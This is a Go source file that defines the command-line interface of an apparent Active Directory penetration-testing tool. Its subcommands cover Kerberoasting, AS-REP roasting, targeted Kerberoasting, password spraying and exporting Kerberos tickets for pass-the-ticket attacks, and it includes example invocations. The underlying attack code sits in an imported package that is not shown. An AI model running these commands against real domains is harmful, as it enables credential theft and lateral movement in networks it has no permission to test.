package main

import (
	"os"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/kerberos"
)

var kerberoastCmd = &cobra.Command{
	Use:   "kerberoast",
	Short: "Perform Kerberoasting attack",
	Long: `Request TGS tickets for all users with SPNs and extract
hashes for offline cracking with Hashcat.`,
	Example: `  # Domain-joined machine
  stingad kerberoast

  # Non-domain-joined
  stingad -d evilcorp.net -c 10.10.10.10 -u admin -p P@ssw0rd kerberoast`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := kerberos.Kerberoast(); err != nil {
			output.PrintError("Kerberoast failed: %v", err)
			os.Exit(1)
		}
	},
}

var asreproastCmd = &cobra.Command{
	Use:   "asreproast",
	Short: "Perform AS-REP Roasting attack",
	Long: `Target users without Kerberos pre-authentication required and extract
AS-REP hashes for offline cracking with Hashcat.`,
	Example: `  # Domain-joined machine
  stingad asreproast

  # Non-domain-joined
  stingad -d evilcorp.net -c 10.10.10.10 -u admin -p P@ssw0rd asreproast`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := kerberos.ASREPRoast(); err != nil {
			output.PrintError("AS-REP Roast failed: %v", err)
			os.Exit(1)
		}
	},
}

var targetedKerberoastCmd = &cobra.Command{
	Use:   "targeted-kerberoast",
	Short: "Targeted Kerberoasting attack",
	Long: `Find users with writable servicePrincipalName attribute, set a temporary SPN,
Kerberoast them, then restore to original state. Useful when you have GenericWrite
or WriteSPN permissions on user accounts.`,
	Example: `  # Domain-joined machine
  stingad targeted-kerberoast

  # Non-domain-joined
  stingad -d evilcorp.net -c 10.10.10.10 -u admin -p P@ssw0rd targeted-kerberoast`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := kerberos.TargetedKerberoast(); err != nil {
			output.PrintError("Targeted Kerberoast failed: %v", err)
			os.Exit(1)
		}
	},
}

var exportTGTCmd = &cobra.Command{
	Use:   "export-tgt",
	Short: "Export TGT (Ticket Granting Ticket) to .kirbi format",
	Long: `Export the current user's TGT to a .kirbi file that can be used with
Mimikatz or Rubeus for pass-the-ticket attacks.`,
	Example: `  # Export TGT
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-tgt

  # Export to specific directory
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-tgt --outdir /tmp/tickets`,
	Run: func(cmd *cobra.Command, args []string) {
		outdir, _ := cmd.Flags().GetString("outdir")
		if outdir == "" {
			outdir = "."
		}

		if _, err := kerberos.ExportTGT(outdir, kerberos.FormatKirbi); err != nil {
			output.PrintError("TGT export failed: %v", err)
			os.Exit(1)
		}
	},
}

var exportTGSCmd = &cobra.Command{
	Use:   "export-tgs",
	Short: "Export TGS ticket for a specific SPN to .kirbi format",
	Long: `Request and export a TGS ticket for a specified Service Principal Name (SPN)
to a .kirbi file that can be used with Mimikatz or Rubeus.`,
	Example: `  # Export TGS for specific SPN
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-tgs --spn HTTP/web.corp.local

  # Export to specific directory
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-tgs --spn CIFS/dc01 --outdir /tmp`,
	Run: func(cmd *cobra.Command, args []string) {
		spn, _ := cmd.Flags().GetString("spn")
		if spn == "" {
			output.PrintError("SPN is required (use --spn)")
			os.Exit(1)
		}

		outdir, _ := cmd.Flags().GetString("outdir")
		if outdir == "" {
			outdir = "."
		}

		if _, err := kerberos.ExportTGSForSPN(spn, outdir, kerberos.FormatKirbi); err != nil {
			output.PrintError("TGS export failed: %v", err)
			os.Exit(1)
		}
	},
}

var exportAllTGSCmd = &cobra.Command{
	Use:   "export-all-tgs",
	Short: "Export TGS tickets for all SPNs (Kerberoasting + Ticket Export)",
	Long: `Request TGS tickets for all users with SPNs and export them to .kirbi format.
This combines Kerberoasting enumeration with ticket export for offline analysis
and pass-the-ticket attacks.`,
	Example: `  # Export all TGS tickets
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-all-tgs

  # Export to specific directory
  stingad -d corp.local -c 10.10.10.10 -u bob -p Pass123 export-all-tgs --outdir /tmp/tickets`,
	Run: func(cmd *cobra.Command, args []string) {
		outdir, _ := cmd.Flags().GetString("outdir")
		if outdir == "" {
			outdir = "."
		}

		if _, err := kerberos.ExportAllSPNTickets(outdir, kerberos.FormatKirbi); err != nil {
			output.PrintError("Bulk TGS export failed: %v", err)
			os.Exit(1)
		}
	},
}

var ticketInfoCmd = &cobra.Command{
	Use:   "ticket-info",
	Short: "Parse and display information about a .kirbi ticket file",
	Long: `Read a .kirbi ticket file and display its contents including realm,
server name, and encryption type.`,
	Example: `  # Parse ticket file
  stingad ticket-info --file TGT_bob@CORP.LOCAL.kirbi`,
	Run: func(cmd *cobra.Command, args []string) {
		file, _ := cmd.Flags().GetString("file")
		if file == "" {
			output.PrintError("Ticket file is required (use --file)")
			os.Exit(1)
		}

		if err := kerberos.ParseTicketInfo(file); err != nil {
			output.PrintError("Failed to parse ticket: %v", err)
			os.Exit(1)
		}
	},
}

var sprayCmd = &cobra.Command{
	Use:   "spray",
	Short: "Password spraying attack",
	Long: `Perform safe Kerberos-based password spraying with badPwdCount checking
to avoid account lockouts.`,
	Example: `  # Basic spray
  stingad spray --spray-password Summer2024!

  # With delay between attempts
  stingad spray --spray-password Summer2024! --delay 1000`,
	Run: func(cmd *cobra.Command, args []string) {
		sprayPassword, _ := cmd.Flags().GetString("spray-password")
		sprayDelay, _ := cmd.Flags().GetInt("delay")

		if sprayPassword == "" {
			output.PrintError("Password is required. Use --spray-password flag")
			os.Exit(1)
		}

		if err := kerberos.PasswordSpray(sprayPassword, sprayDelay); err != nil {
			output.PrintError("Password spray failed: %v", err)
			os.Exit(1)
		}
	},
}

func init() {
	// Spray flags
	sprayCmd.Flags().String("spray-password", "", "Password to spray (required)")
	sprayCmd.Flags().Int("delay", 0, "Delay between attempts in milliseconds")

	// Ticket export flags
	exportTGTCmd.Flags().String("outdir", ".", "Output directory for ticket files")
	exportTGSCmd.Flags().String("spn", "", "Service Principal Name (required)")
	exportTGSCmd.Flags().String("outdir", ".", "Output directory for ticket files")
	exportAllTGSCmd.Flags().String("outdir", ".", "Output directory for ticket files")
	ticketInfoCmd.Flags().String("file", "", "Path to .kirbi ticket file (required)")

	rootCmd.AddCommand(assignGroup(groupCreds,
		kerberoastCmd,
		asreproastCmd,
		targetedKerberoastCmd,
		sprayCmd,
		exportTGTCmd,
		exportTGSCmd,
		exportAllTGSCmd,
		ticketInfoCmd,
	)...)
}
